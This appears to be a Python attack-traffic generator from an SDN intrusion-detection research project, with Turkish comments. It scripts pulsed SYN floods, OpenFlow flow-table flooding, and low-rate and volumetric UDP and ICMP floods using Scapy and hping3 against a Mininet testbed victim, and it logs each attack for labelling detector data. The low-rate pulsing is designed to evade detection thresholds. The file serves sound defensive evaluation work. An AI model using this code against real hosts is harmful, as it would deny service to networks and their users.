#!/usr/bin/env python3
"""Saldırı üreticisi — yalnızca yalıtılmış Mininet testbed'i için.

Bu betik, bu projenin savunma (tespit) tarafını değerlendirmek üzere üretilen
saldırı trafiğini oluşturur. Kapsam CLAUDE.md ve PROJE_PLANI.md'de sabittir:
tek bir sanal makinede koşan Mininet topolojisinde, yalnızca testbed'in kurban
host'una (varsayılan 10.0.0.1) yönelir. Dış ağ hedefi yoktur; IP sahteciliği
yoktur (saldırganlar kendi gerçek IP'lerini kullanır, karar 9). Amaç, modelin
ve eşik dedektörlerinin bu trafiği yakalayıp yalnızca saldırgan akışı
engelleyebildiğini ölçmektir.

Bir saldırgan host'un (h6/h9) namespace'inde çalışır; deney koşucusu başlatır.
Her saldırı dilimi başlangıç/bitiş zamanını attack_log.csv'ye yazar
(traffic/attack_log.py); etiketleme ve mitigation latency bu loga dayanır.

Türler (PROJE_PLANI.md Adım 4):
  syn-pulse      kısa SYN patlaması + sessizlik (düşük ortalama hız) — Scapy
  table-flood    sabit kaynak, her pakette farklı hedef port — Scapy
  slow-udp       hacim eşiğinin altında sürekli UDP, tek akış — hping3
  low-icmp       düşük hızlı ICMP — hping3
  volumetric-udp kontrol senaryosu: yüksek hızlı UDP, tek akış — hping3

Zamanlama darbe gerektiren türlerde (syn-pulse, table-flood) Scapy ile yapılır;
diğerleri hping3'e bırakılır. Her tür parametriktir (hız, darbe süresi, aralık,
toplam süre), böylece "ortalama hız meşru trafiğin altında" koşulu ayarlanabilir.
"""

import argparse
import os
import random
import signal
import subprocess
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import attack_log  # noqa: E402

DEFAULT_TARGET = "10.0.0.1"
DEFAULT_HTTP_PORT = 80
DEFAULT_UDP_PORT = 53
# hping3 UDP saldırılarında sabit kaynak port. Verilmezse hping3 her pakette
# kaynak portu artırır: her paket yeni bir 5'li akış ve PacketIn olur, kontrol
# kanalı sınırı (karar 15) trafiği kenarda düşürür. Sabit port = tek akış.
UDP_ATTACK_SPORT = 40000
# ICMP veri boyutu: Linux ping'iyle aynı (56 bayt veri -> 98 baytlık çerçeve).
# hping3 varsayılanı 0'dır (42 bayt); model saldırıyı paket boyutundan ezberler.
ICMP_PING_DATA = 56

_stop = {"flag": False}


def _install_signal_handlers():
    def _handle(_sig, _frame):
        _stop["flag"] = True
    signal.signal(signal.SIGTERM, _handle)
    signal.signal(signal.SIGINT, _handle)


def _my_ip():
    """Bu host'un birincil IPv4 adresi (saldırgan IP olarak loglanır)."""
    out = subprocess.run(["hostname", "-I"], capture_output=True, text=True).stdout
    for tok in out.split():
        if tok.startswith("10.0.0."):
            return tok
    return out.split()[0] if out.split() else "0.0.0.0"


def _have(binary):
    return subprocess.run(["which", binary], stdout=subprocess.DEVNULL,
                          stderr=subprocess.DEVNULL).returncode == 0


# ------------------------------------------------------------- Scapy tabanlı
def _load_scapy():
    from scapy.all import IP, TCP, conf  # noqa: N811
    return IP, TCP, conf


def paced_send(send_one, make_pkt, rate, count=None, deadline=None,
               clock=time.time, sleep=time.sleep):
    """Paketleri `rate` paket/s ile, zaman çizelgesine göre gönderir.

    i. paket başlangıçtan i/rate saniye sonra gider; gönderim maliyeti
    zamanlamayı kaydırmaz (her paketten sonra sabit uyumak, maliyeti hızdan
    düşer: eski kod 300 istenince ~95 akış/s gönderiyordu). Geride kalınırsa
    beklemeden gönderilir. count veya deadline'dan biri dolunca durur.
    Gönderilen paket sayısını döndürür.
    """
    interval = 1.0 / rate
    start = clock()
    sent = 0
    while not _stop["flag"]:
        if count is not None and sent >= count:
            break
        due = start + sent * interval
        if deadline is not None and due >= deadline:
            break
        now = clock()
        if due > now:
            sleep(due - now)
        send_one(make_pkt(sent))
        sent += 1
    return sent


def attack_syn_pulse(target, attacker_ip, log, dport, rate, pulse, gap, duration):
    """Darbeli TCP SYN: pulse saniye SYN gönder, gap saniye sustur; tekrar et.

    rate: darbe sırasında saniyedeki SYN sayısı. Ortalama hız
    rate * pulse / (pulse + gap) olur; meşru trafiğin altında kalacak şekilde seç.
    """
    IP, TCP, conf = _load_scapy()
    sock = conf.L3socket()  # bir kez aç; paket başına soket açmak hızı düşürür
    deadline = time.time() + duration
    params = {"dport": dport, "rate": rate, "pulse": pulse, "gap": gap}

    def make_pkt(_i):
        # Her pakette kaynak port değişir; hedef sabit. TCP bayrağı yalnızca SYN.
        return IP(dst=target) / TCP(sport=random.randint(1024, 65535),
                                    dport=dport, flags="S")

    while time.time() < deadline and not _stop["flag"]:
        ep = log.start(attack_log.SYN_PULSE, attacker_ip, target, params)
        n = max(1, int(pulse * rate))
        sent = paced_send(sock.send, make_pkt, rate, count=n)
        log.end(ep, extra_params={"sent": sent})
        # Sessizlik dilimi: onay kuralını (30 s'de 2 tespit) sınayan darbe arası.
        sleep_until = time.time() + gap
        while time.time() < sleep_until and not _stop["flag"]:
            time.sleep(min(0.2, sleep_until - time.time()))


def attack_table_flood(target, attacker_ip, log, rate, duration, ports):
    """OpenFlow tablo şişirme: sabit kaynak IP, her pakette farklı hedef port.

    Her yeni (src,dst,proto,sport,dport) beşlisi anahtarlayıcıda yeni kural ve
    kontrolcüde PacketIn üretir. Düşük paket hızıyla (rate) çok sayıda yeni akış
    açılır; 1000 kurallık tablo dolunca meşru yeni akışlar kurulamaz.
    """
    IP, TCP, conf = _load_scapy()
    sock = conf.L3socket()
    deadline = time.time() + duration
    params = {"rate": rate, "ports": ports}

    def make_pkt(i):
        # Her akış tek paket, hedef port 1..ports arasında döner: kural açılır,
        # kısa ömürlü olduğu için FlowRemoved ile de telemetriye girer.
        return IP(dst=target) / TCP(sport=random.randint(1024, 65535),
                                    dport=i % ports + 1, flags="S")

    ep = log.start(attack_log.TABLE_FLOOD, attacker_ip, target, params)
    sent = 0
    try:
        sent = paced_send(sock.send, make_pkt, rate, deadline=deadline)
    finally:
        log.end(ep, extra_params={"sent": sent})


# ------------------------------------------------------------- hping3 tabanlı
def _run_hping(args, target, attacker_ip, atype, params, duration, log):
    """hping3'ü duration saniye çalıştırır, dilimi loglar. hping3 root ister."""
    if not _have("hping3"):
        sys.exit("hping3 bulunamadı; apt ile kurun")
    ep = log.start(atype, attacker_ip, target, params)
    proc = subprocess.Popen(["hping3"] + args + [target],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        deadline = time.time() + duration
        while time.time() < deadline and not _stop["flag"]:
            if proc.poll() is not None:
                break
            time.sleep(0.2)
    finally:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
        log.end(ep)


def attack_slow_udp(target, attacker_ip, log, dport, interval_us, duration):
    """Hacim eşiğinin altında sürekli UDP (varsayılan ~20 paket/s), tek akış."""
    _run_hping(["--udp", "-s", str(UDP_ATTACK_SPORT), "-k", "-p", str(dport),
                "-i", "u%d" % interval_us, "-d", "64"],
               target, attacker_ip, attack_log.SLOW_UDP,
               {"dport": dport, "interval_us": interval_us,
                "sport": UDP_ATTACK_SPORT}, duration, log)


def attack_low_icmp(target, attacker_ip, log, interval_us, duration, data=ICMP_PING_DATA):
    """Düşük hızlı ICMP echo; paket boyutu meşru ping'le aynı (data bayt veri)."""
    _run_hping(["--icmp", "-i", "u%d" % interval_us, "-d", str(data)],
               target, attacker_ip, attack_log.LOW_ICMP,
               {"interval_us": interval_us, "data": data}, duration, log)


def attack_volumetric_udp(target, attacker_ip, log, dport, duration):
    """Kontrol senaryosu: yüksek hızlı UDP (eşik dedektörü de yakalamalı).

    Tek akış: ilk paketten sonra kural yazılır, trafik hat hızında akar.
    """
    _run_hping(["--udp", "-s", str(UDP_ATTACK_SPORT), "-k", "-p", str(dport),
                "--flood", "-d", "512"],
               target, attacker_ip, attack_log.VOLUMETRIC_UDP,
               {"dport": dport, "mode": "flood", "sport": UDP_ATTACK_SPORT},
               duration, log)


# ------------------------------------------------------------------------ CLI
def main(argv=None):
    parser = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--target", default=DEFAULT_TARGET,
                        help="kurban IP (testbed içi, varsayılan %s)" % DEFAULT_TARGET)
    parser.add_argument("--attacker-ip", default=None,
                        help="loglanacak saldırgan IP (varsayılan: bu host)")
    parser.add_argument("--log", default="data/raw/attack_log.csv")
    parser.add_argument("--duration", type=float, default=120.0)
    sub = parser.add_subparsers(dest="attack", required=True)

    p = sub.add_parser("syn-pulse")
    p.add_argument("--dport", type=int, default=DEFAULT_HTTP_PORT)
    p.add_argument("--rate", type=float, default=1000.0, help="darbe içi SYN/s")
    p.add_argument("--pulse", type=float, default=0.5, help="darbe süresi (s)")
    p.add_argument("--gap", type=float, default=7.0, help="darbeler arası sessizlik (s)")

    p = sub.add_parser("table-flood")
    p.add_argument("--rate", type=float, default=20.0, help="yeni akış/s")
    p.add_argument("--ports", type=int, default=65000, help="dönülecek hedef port sayısı")

    p = sub.add_parser("slow-udp")
    p.add_argument("--dport", type=int, default=DEFAULT_UDP_PORT)
    p.add_argument("--interval-us", type=int, default=50000, help="paket arası (µs)")

    p = sub.add_parser("low-icmp")
    p.add_argument("--interval-us", type=int, default=100000)
    p.add_argument("--data", type=int, default=ICMP_PING_DATA, help="ICMP veri baytı")

    p = sub.add_parser("volumetric-udp")
    p.add_argument("--dport", type=int, default=DEFAULT_UDP_PORT)

    args = parser.parse_args(argv)
    attacker_ip = args.attacker_ip or _my_ip()
    _install_signal_handlers()

    with attack_log.AttackLogWriter(args.log) as log:
        if args.attack == "syn-pulse":
            attack_syn_pulse(args.target, attacker_ip, log, args.dport, args.rate,
                             args.pulse, args.gap, args.duration)
        elif args.attack == "table-flood":
            attack_table_flood(args.target, attacker_ip, log, args.rate,
                               args.duration, args.ports)
        elif args.attack == "slow-udp":
            attack_slow_udp(args.target, attacker_ip, log, args.dport,
                            args.interval_us, args.duration)
        elif args.attack == "low-icmp":
            attack_low_icmp(args.target, attacker_ip, log, args.interval_us,
                            args.duration, args.data)
        elif args.attack == "volumetric-udp":
            attack_volumetric_udp(args.target, attacker_ip, log, args.dport,
                                  args.duration)


if __name__ == "__main__":
    main()
